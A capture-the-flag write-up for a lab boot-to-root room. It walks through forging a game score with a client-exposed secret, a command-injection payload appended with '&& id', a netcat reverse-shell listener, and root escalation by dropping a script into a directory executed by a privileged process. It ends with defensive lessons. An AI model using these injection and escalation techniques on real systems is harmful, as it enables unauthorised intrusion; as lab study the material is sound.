# SQ1: The Unwinnable Game

**Room:** [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)  
**Difficulty:** Easy  
**Category:** Boot2Root  
**Date:** December 2026

## Objective

I worked through the room's story about Cypher Creek being locked down by a ransomware-style arcade game. The game itself was intentionally unwinnable. My objective was to assess the host behind the portal, gain an initial foothold, escalate privileges, and locate five flags.

## Tools Used

- Nmap
- Firefox Developer Tools (Console, Network tab, and page source)
- Netcat
- Bash
- Python 3

## 1. Reconnaissance

I began with a service-version scan:

```bash
nmap -sV 10.128.187.127
```

The scan identified two open ports:

```text
22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu
31337/tcp open  http     Werkzeug httpd 3.1.9 (Python 3.12.3)
```

The Werkzeug service on port 31337 indicated that the web portal was likely a Python application.

## 2. Client-side trust flaw

The portal presented a whack-a-mole game. I inspected the page source and found the JavaScript files `sha256.js` and `game.js`. In `game.js`, I found a signing secret exposed in the client-side code:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
```

The `submitScore()` function used this value to sign the submitted score before sending it to `/api/score`. Because the secret was delivered to the browser, I could inspect it and call the page's own function from the developer console:

```js
submitScore(999999)
```

The application accepted the forged score and redirected me to `/vault`.

**Finding:** A signing secret and trust decision were exposed to the client. Client-side code and secrets cannot be trusted to protect server-side operations.

## 3. Flag 1

The `/vault` page displayed the first flag. I have not reproduced flag values in this public write-up.

## 4. Command injection in the recovery form

The vault contained a file-recovery form. I inspected `vault.js` and saw that the household value was sent to `/api/recover`. A normal value produced shell-like status output, so I tested whether the input reached a command interpreter.

Using the lab input:

```text
creekside_inn && id
```

the response included:

```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

This confirmed command injection and showed that the vulnerable service was running as the `relay` user.

## 5. Initial foothold

I started a Netcat listener on my attacking machine:

```bash
nc -lvnp 4444
```

My first reverse-shell attempt failed because I used the wrong local interface address. I checked the interfaces with `ip a` and used the VPN address assigned to `tun0`. The callback connected as `relay`.

The initial shell was not a fully interactive TTY. I stabilised it with a Python PTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

I then used the appropriate terminal settings on my attacking machine and exported `TERM=xterm` in the shell.

## 6. Flag 2 — user.txt

After obtaining the `relay` shell, I checked the user's home directory:

```bash
ls -la /home/relay
cat /home/relay/user.txt
```

The second flag was stored in `/home/relay/user.txt`. The flag value is redacted here.

## 7. Reviewing the application source

I examined the application's source with:

```bash
cat app.py
```

The code confirmed the two weaknesses identified earlier: the score-signing secret was deliberately exposed to the client, and the household input was concatenated into a shell command:

```python
SCORE_SECRET = "yeti-loves-round-numbers"
cmd = "/opt/cypher-stream/recover.sh " + household
```

This source review connected the observed behaviour to the underlying implementation.

## 8. Flag 3 — notes left behind

I searched for flag-related files:

```bash
find / -iname "*flag*" -type f 2>/dev/null
```

This located `/opt/cypher-stream/flag_enum.txt`. The file contained the third flag as plain text. Its value is redacted in this write-up.

## 9. Flag 4 — deterministic password generation

In `/opt/cypher-stream/`, I found `keygen.py` and `relay-maintenance-runner.py`. The key generator derived an operator password from the system hostname and a fixed salt:

```python
ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

I ran the script on the target:

```bash
python3 /opt/cypher-stream/keygen.py
```

It generated the password for the `operator` account. I then switched users and read the operator flag:

```bash
su operator
cat /home/operator/operator.txt
```

The fourth flag value is redacted.

## 10. Flag 5 — privilege escalation to root

The `/home/operator/README` file described a maintenance directory watched by a privileged process. I inspected `relay-maintenance-runner.py` and found that it executed regular files placed in `/home/operator/maintenance/` by the `operator` account.

I created a small script in that directory to copy the root flag to a readable temporary location:

```bash
echo '#!/bin/bash' > /home/operator/maintenance/task.sh
echo 'cat /root/root.txt > /tmp/root_flag.txt' >> /home/operator/maintenance/task.sh
echo 'chmod 666 /tmp/root_flag.txt' >> /home/operator/maintenance/task.sh
```

The maintenance process picked up and executed the script. I then read the copied flag:

```bash
cat /tmp/root_flag.txt
```

The fifth flag value is redacted.

## Problems I faced and how I fixed them

- **Wrong reverse-shell IP:** I initially used my local network interface address instead of the VPN interface address. Checking `ip a` and using the `tun0` address resolved the issue.
- **Unstable shell:** The first shell did not provide a proper TTY. I spawned a PTY with Python and adjusted the terminal settings.
- **Multi-line commands breaking:** Writing the maintenance script with one `echo` command per line was more reliable in the unstable shell.
- **Password typo:** I mistyped a character when entering the generated operator password. Checking the value carefully resolved the authentication failure.

## What I learned

- Client-side code must not contain secrets or be responsible for enforcing security decisions that matter to the server.
- Concatenating untrusted input into shell commands creates a command-injection vulnerability.
- A password derived from predictable values such as a hostname and fixed salt is not a secure secret.
- A privileged automation process must not execute arbitrary files just because they appear in a watched directory or have an expected owner.
- Checking the correct VPN interface is essential when troubleshooting reverse-shell callbacks.

## Defensive recommendations

- Keep signing keys and validation logic on the server.
- Avoid building shell command strings from user input. Use safe argument arrays with `subprocess.run(..., shell=False)` and validate inputs.
- Generate credentials with cryptographically secure randomness and store them securely.
- Restrict privileged automation. Validate tasks and their provenance, minimise privileges, and use narrowly scoped, audited mechanisms.

---

*This write-up records my learning and methodology. Flag values have been redacted. Screenshots from the supplied archive have not yet been added to this repository.*
